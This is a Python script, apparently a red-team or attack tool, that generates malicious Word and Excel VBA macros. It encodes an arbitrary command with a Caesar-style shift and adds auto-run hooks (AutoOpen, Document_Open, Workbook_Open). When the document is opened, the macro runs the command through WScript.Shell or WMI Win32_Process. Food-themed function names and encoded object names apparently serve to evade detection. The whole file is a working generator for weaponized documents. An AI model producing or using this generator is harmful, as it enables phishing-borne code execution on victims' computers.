import sys
import base64

def help():
  print("Usage: ./generate_macro.py <type> <payload> <caesar_shift>")
  exit()

def vba_compatible_encrypt(text, shift=17):
    result = []
    print(f"Encrypting text with shift {shift}")
    for char in text:
        # Get the standard ASCII code of the character
        ascii_val = ord(char)
        
        # Shift forward by 17 to match the VBA script's subtraction (-17)
        shifted_val = ascii_val + shift
        
        # Format as a 3-digit string with leading zeros (e.g., 65 -> '065')
        three_digit_str = f"{shifted_val:03d}"
        
        result.append(three_digit_str)
        
    return "".join(result)

try:
  macro_type = sys.argv[1]
  payload = sys.argv[2]
  if len(sys.argv) > 3:
    caesar_shift = int(sys.argv[3])
  else:
    caesar_shift = 17
  if len(sys.argv) > 4:
    run_type = sys.argv[4]
  else:
    run_type = "wscript"
except:
  help()


macro_ceasar_cipher = f"""
Function Pears(Beets)
    Pears = Chr(Beets - {caesar_shift})
End Function

Function Strawberries(Grapes)
    Strawberries = Left(Grapes, 3)
End Function

Function Almonds(Jelly)
    Almonds = Right(Jelly, Len(Jelly) - 3)
End Function

Function Nuts(Milk)
    Do
    Oatmilk = Oatmilk + Pears(Strawberries(Milk))
    Milk = Almonds(Milk)
    Loop While Len(Milk) > 0
    Nuts = Oatmilk
End Function
"""

macro_xls_payload= """
Sub Auto_Open()
    MyMacro
End Sub

Sub Workbook_Open()
    MyMacro
End Sub

"""

macro_doc_payload= """
Sub AutoOpen()
	MyMacro
End Sub

Sub Document_Open()
	MyMacro
End Sub

"""

macro_payload= """
Sub MyMacro()
  Dim Apples As String
  Dim Water As String

"""

payload = vba_compatible_encrypt(payload, caesar_shift)
for i in range(0, len(payload), 50):
  macro_payload = macro_payload + "        Apples = Apples + " + '"' + payload[i:i + 50] + '"\n'

if run_type == "wscript":
  wscript_shell = "WScript.Shell"
  wscript_shell = vba_compatible_encrypt(wscript_shell, caesar_shift)
  macro_payload = macro_payload + f"""
  Water = Nuts(Apples)
  CreateObject(Nuts("{wscript_shell}")).Run Water
End Sub
"""
else:
  winmgts = "winmgmts:"
  winmgts = vba_compatible_encrypt(winmgts, caesar_shift)
  win32_process = "Win32_Process"
  win32_process = vba_compatible_encrypt(win32_process, caesar_shift)
  macro_payload = macro_payload + f"""
  Water = Nuts(Apples)
  GetObject(Nuts("{winmgts}")).Get(Nuts("{win32_process}")).Create Water, Tea, Coffee, Napkin

End Sub

"""


macro_payload = macro_ceasar_cipher + macro_payload
if macro_type == "xls":
    macro_payload = macro_xls_payload + macro_payload
elif macro_type == "doc":
    macro_payload = macro_doc_payload + macro_payload
else:
    macro_payload = macro_doc_payload + macro_payload

print(macro_payload)

